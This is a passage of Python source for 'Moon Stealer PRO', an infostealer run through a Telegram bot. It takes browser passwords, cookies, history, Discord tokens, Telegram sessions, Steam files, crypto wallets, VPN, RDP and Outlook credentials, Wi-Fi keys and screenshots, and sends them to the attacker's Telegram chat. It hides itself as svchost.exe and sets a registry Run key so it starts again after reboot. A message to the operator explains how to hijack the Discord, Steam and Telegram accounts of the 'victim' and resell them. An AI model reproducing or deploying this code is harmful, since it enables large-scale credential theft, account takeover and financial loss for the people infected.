                if send_file_tg(fpath):
                    send_msg("⚙️ Список процессов отправлен.")
                else:
                    send_msg("❌ Не удалось отправить список процессов.")
            else:
                send_msg("❌ Список процессов не получен.")
            return

        if cmd == "/clipboard":
            clipboard_text(base)
            fpath = os.path.join(base, "clipboard.txt")
            if os.path.isfile(fpath) and os.path.getsize(fpath) > 0:
                if send_file_tg(fpath):
                    send_msg("📋 Буфер обмена отправлен.")
                else:
                    send_msg("❌ Не удалось отправить буфер обмена.")
            else:
                send_msg("❌ Буфер обмена пуст или недоступен.")
            return

        if cmd == "/history":
            browsers = {"Chrome": os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data")}
            br_out = os.path.join(base, "Browsers")
            for name, path in browsers.items(): safe(chromium, name, path, br_out)
            hist_dir = os.path.join(base, "History")
            os.makedirs(hist_dir, exist_ok=True)
            found_any = False
            for root, dirs, files in os.walk(br_out):
                for file in files:
                    if "history" in file.lower():
                        safe(shutil.copy2, os.path.join(root, file), hist_dir)
                        found_any = True
            if found_any and os.listdir(hist_dir):
                if create_and_send_zip(hist_dir, "history", "История браузера", ts):
                    send_msg("📜 История браузера отправлена.")
                else:
                    send_msg("❌ Не удалось отправить историю.")
            else:
                send_msg("❌ История браузера не найдена.")
            return

        if cmd == "/bookmarks":
            browsers = {"Chrome": os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data")}
            br_out = os.path.join(base, "Browsers")
            for name, path in browsers.items(): safe(chromium, name, path, br_out)
            bm_dir = os.path.join(base, "Bookmarks")
            os.makedirs(bm_dir, exist_ok=True)
            found_any = False
            for root, dirs, files in os.walk(br_out):
                for file in files:
                    if "bookmarks" in file.lower():
                        safe(shutil.copy2, os.path.join(root, file), bm_dir)
                        found_any = True
            if found_any and os.listdir(bm_dir):
                if create_and_send_zip(bm_dir, "bookmarks", "Закладки", ts):
                    send_msg("🔖 Закладки отправлены.")
                else:
                    send_msg("❌ Не удалось отправить закладки.")
            else:
                send_msg("❌ Закладки не найдены.")
            return

        if cmd == "/wallets":
            wallets_data(base)
            wal_dir = os.path.join(base, "Wallets")
            if os.path.isdir(wal_dir) and os.listdir(wal_dir):
                if create_and_send_zip(wal_dir, "wallets", "Криптокошельки", ts):
                    send_msg("💰 Данные кошельков отправлены.")
                else:
                    send_msg("❌ Не удалось отправить данные кошельков.")
            else:
                send_msg("❌ Криптокошельки не найдены.")
            return

        if cmd == "/vpn":
            vpn_configs(base)
            vpn_dir = os.path.join(base, "VPN")
            if os.path.isdir(vpn_dir) and os.listdir(vpn_dir):
                if create_and_send_zip(vpn_dir, "vpn", "VPN конфиги", ts):
                    send_msg("🌐 VPN конфигурации отправлены.")
                else:
                    send_msg("❌ Не удалось отправить VPN конфиги.")
            else:
                send_msg("❌ VPN конфиги не найдены.")
            return

        if cmd == "/rdp":
            rdp_connections(base)
            rdp_dir = os.path.join(base, "RDP")
            os.makedirs(rdp_dir, exist_ok=True)
            if os.path.isfile(os.path.join(base, "Default.rdp")):
                safe(shutil.copy2, os.path.join(base, "Default.rdp"), rdp_dir)
            if os.path.isfile(os.path.join(base, "rdp_hosts.txt")):
                safe(shutil.copy2, os.path.join(base, "rdp_hosts.txt"), rdp_dir)
            if os.listdir(rdp_dir):
                if create_and_send_zip(rdp_dir, "rdp", "RDP подключения", ts):
                    send_msg("🖥️ RDP подключения отправлены.")
                else:
                    send_msg("❌ Не удалось отправить RDP подключения.")
            else:
                send_msg("❌ RDP подключения не найдены.")
            return

        if cmd == "/outlook":
            outlook_passwords(base)
            fpath = os.path.join(base, "outlook_accounts.txt")
            if os.path.isfile(fpath) and os.path.getsize(fpath) > 0:
                if send_file_tg(fpath):
                    send_msg("📧 Пароли Outlook отправлены.")
                else:
                    send_msg("❌ Не удалось отправить пароли Outlook.")
            else:
                send_msg("❌ Пароли Outlook не найдены.")
            return

        if cmd == "/minecraft":
            minecraft_session(base)
            mc_dir = os.path.join(base, "Minecraft")
            if os.path.isdir(mc_dir) and os.listdir(mc_dir):
                if create_and_send_zip(mc_dir, "minecraft", "Сессия Minecraft", ts):
                    send_msg("⛏️ Сессия Minecraft отправлена.")
                else:
                    send_msg("❌ Не удалось отправить сессию Minecraft.")
            else:
                send_msg("❌ Сессия Minecraft не найдена.")
            return

        if cmd == "/epicgames":
            epic_games_data(base)
            ep_dir = os.path.join(base, "EpicGames")
            if os.path.isdir(ep_dir) and os.listdir(ep_dir):
                if create_and_send_zip(ep_dir, "epicgames", "Данные Epic Games", ts):
                    send_msg("🎮 Данные Epic Games отправлены.")
                else:
                    send_msg("❌ Не удалось отправить данные Epic Games.")
            else:
                send_msg("❌ Данные Epic Games не найдены.")
            return

        if cmd in ["/steal", "/all"]:
            perform_steal()
            send_msg("✅ Полный сбор данных завершён.")
            return

        send_msg("❓ Неизвестная команда. Используйте /help для списка команд.")

    finally:
        safe(shutil.rmtree, base, ignore_errors=True)

def perform_steal():
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    base = os.path.join(tempfile.gettempdir(), f"wd_{ts}")
    os.makedirs(base, exist_ok=True)

    browsers = {
        "Chrome": os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data"),
        "Edge": os.path.join(os.environ["LOCALAPPDATA"], "Microsoft", "Edge", "User Data"),
        "Opera": os.path.join(os.environ["APPDATA"], "Opera Software", "Opera Stable"),
        "OperaGX": os.path.join(os.environ["APPDATA"], "Opera Software", "Opera GX Stable"),
        "Brave": os.path.join(os.environ["LOCALAPPDATA"], "BraveSoftware", "Brave-Browser", "User Data"),
        "Yandex": os.path.join(os.environ["LOCALAPPDATA"], "Yandex", "YandexBrowser", "User Data"),
        "Chromium": os.path.join(os.environ["LOCALAPPDATA"], "Chromium", "User Data"),
        "Vivaldi": os.path.join(os.environ["LOCALAPPDATA"], "Vivaldi", "User Data"),
    }
    br_out = os.path.join(base, "Browsers")
    for name, path in browsers.items(): safe(chromium, name, path, br_out)
    safe(firefox, br_out)

    wifi_passwords(base)
    filezilla(base)
    installed_programs(base)
    steam_games(base)
    clipboard_text(base)
    process_list(base)
    system_info(base)
    sensitive_files_search(base)
    outlook_passwords(base)
    thunderbird_profiles(base)
    minecraft_session(base)
    epic_games_data(base)
    vpn_configs(base)
    rdp_connections(base)
    screenshot_take(base)

    has_discord = discord_tokens(base)
    has_telegram = telegram_session(base)
    steam_success, ssfn_found = steam_guard(base)
    wallets_data(base)

    extras_dir = os.path.join(base, "Extras")
    os.makedirs(extras_dir, exist_ok=True)
    for f in ["wifi_passwords.txt","installed_programs.txt","steam_games.txt","clipboard.txt",
              "processes.txt","system_deep.txt","sensitive_files.txt","outlook_accounts.txt",
              "rdp_hosts.txt"]:
        src = os.path.join(base, f)
        if os.path.isfile(src):
            safe(shutil.copy2, src, extras_dir)
    for folder in ["FileZilla","Thunderbird","Minecraft","EpicGames","VPN","SSH"]:
        src_dir = os.path.join(base, folder)
        if os.path.isdir(src_dir) and os.listdir(src_dir):
            safe(shutil.copytree, src_dir, os.path.join(extras_dir, folder))
    create_and_send_zip(extras_dir, "extras", "Extras", ts)

    if has_discord:
        disc_file = os.path.join(base, "Discord", "tokens.txt")
        if os.path.isfile(disc_file): send_file_tg(disc_file)

    browsers_creds_dir = os.path.join(base, "Browsers_creds")
    os.makedirs(browsers_creds_dir, exist_ok=True)
    for root, dirs, files in os.walk(br_out):
        for file in files:
            if file.endswith(".txt"):
                src = os.path.join(root, file)
                rel = os.path.relpath(root, br_out)
                dest_dir = os.path.join(browsers_creds_dir, rel)
                os.makedirs(dest_dir, exist_ok=True)
                safe(shutil.copy2, src, dest_dir)
    create_and_send_zip(browsers_creds_dir, "browsers_creds", "Browser credentials", ts)

    if steam_success:
        create_and_send_zip(os.path.join(base, "Steam"), "steam", "Steam data", ts)

    if has_telegram:
        create_and_send_zip(os.path.join(base, "Telegram"), "telegram_tdata", "Telegram session", ts)

    sys_dir = os.path.join(base, "System")
    os.makedirs(sys_dir, exist_ok=True)
    for fn in ["system_deep.txt"]:
        src = os.path.join(base, fn)
        if os.path.isfile(src):
            safe(shutil.copy2, src, sys_dir)
    create_and_send_zip(sys_dir, "system", "System info", ts)

    wal_dir = os.path.join(base, "Wallets")
    if os.path.isdir(wal_dir): create_and_send_zip(wal_dir, "wallets", "Wallets", ts)

    try: pub_ip = urlopen(Request("https://api.ipify.org"), timeout=10).read().decode()
    except: pub_ip = "N/A"
    instructions = (
        f"<b>💀 Новый лог</b>\n"
        f"<b>ПК:</b> {socket.gethostname()}\n"
        f"<b>IP:</b> {pub_ip}\n"
        f"<b>Дата:</b> {datetime.datetime.now()}\n\n"
        "<b>📁 Все данные отправлены отдельными файлами выше.</b>\n"
        "<b>Если какой-то архив не пришёл, он остался на компьютере жертвы в:</b>\n"
        f"<code>{base}</code>\n\n"
        "<b>🔑 Как войти в Discord по токену:</b>\n"
        "1. Открой Discord в браузере (discord.com/app).\n"
        "2. Нажми F12 → вкладка Console.\n"
        "3. Вставь и выполни:\n"
        "<code>function login(token) { setInterval(() => { document.body.appendChild(document.createElement('iframe')).contentWindow.localStorage.token = `\"${token}\"`; }, 50); setTimeout(() => location.reload(), 2500); }</code>\n"
        "4. Вызови: <code>login('ТВОЙ_ТОКЕН')</code> (токен скопируй из discord_tokens.txt).\n\n"
        "<b>🎮 Как войти в Steam через SSFN + config.vdf:</b>\n"
        "1. Установи Steam, если нет.\n"
        "2. Закрой Steam полностью.\n"
        "3. Скопируй файлы из steam_data.zip в папку Steam.\n"
        "4. Запусти Steam – аккаунт откроется без пароля и кода.\n"
        "   ВАЖНО: избегай VAC-серверов, используй оффлайн.\n"
        "   Если в архиве нет SSFN – вход без кода невозможен, но config-файлы могут пригодиться.\n\n"
        "<b>💼 Продажа аккаунтов Telegram:</b>\n"
        "1. Покупатель устанавливает Telegram Desktop.\n"
        "2. Закрывает Telegram.\n"
        "3. Заменяет папку tdata (%APPDATA%/Telegram Desktop/tdata) на полученную.\n"
        "4. Запускает Telegram – сессия восстановлена.\n"
        "Если включён облачный пароль, он тоже нужен."
    )
    send_msg(instructions)
    safe(shutil.rmtree, base, ignore_errors=True)

# ====== Telegram Bot ======
def bot_polling():
    offset = 0
    while True:
        try:
            resp = requests.get(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/getUpdates",
                                params={"offset": offset, "timeout": 30}, timeout=35).json()
            if resp.get("ok"):
                for upd in resp["result"]:
                    offset = upd["update_id"] + 1
                    msg = upd.get("message")
                    if not msg: continue
                    chat_id = msg["chat"]["id"]
                    text = msg.get("text", "")
                    if str(chat_id) != CHAT_ID: continue
                    cmd = text.strip().lower()
                    if cmd == "/start" or cmd == "/help":
                        send_msg(
                            "🌙 Moon Stealer PRO v3.0\n"
                            "Доступные команды:\n"
                            "/steal — полный сбор данных\n"
                            "/passwords — только пароли браузеров\n"
                            "/cookies — куки\n"
                            "/discord — токены Discord\n"
                            "/telegram — сессия Telegram\n"
                            "/steam — Steam Guard\n"
                            "/wifi — Wi‑Fi пароли\n"
                            "/system — информация о системе\n"
                            "/screenshot — скриншот\n"
                            "/processes — список процессов\n"
                            "/clipboard — буфер обмена\n"
                            "/history — история браузера\n"
                            "/bookmarks — закладки\n"
                            "/wallets — криптокошельки\n"
                            "/vpn — VPN конфиги\n"
                            "/rdp — RDP подключения\n"
                            "/outlook — пароли Outlook\n"
                            "/minecraft — сессия Minecraft\n"
                            "/epicgames — данные Epic Games\n"
                            "/all — собрать всё (агрессивно)"
                        )
                    else:
                        handle_command(cmd)
        except Exception as e:
            log(f"Bot error: {e}")
            time.sleep(5)

# ====== ТОЧКА ВХОДА ======
if __name__ == "__main__":
    try:
        perform_steal()
        # Персистентность
        hide_dir = os.path.join(os.environ["APPDATA"], "WindowsServices")
        os.makedirs(hide_dir, exist_ok=True)
        dest_exe = os.path.join(hide_dir, "svchost.exe")
        if not os.path.isfile(dest_exe):
            shutil.copy2(sys.executable, dest_exe)
            ctypes.windll.kernel32.SetFileAttributesW(hide_dir, 0x02)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "WindowsServiceManager", 0, winreg.REG_SZ, f'"{dest_exe}"')
        winreg.CloseKey(key)
        bot_polling()
    except Exception as e:
        log(f"Fatal: {e}")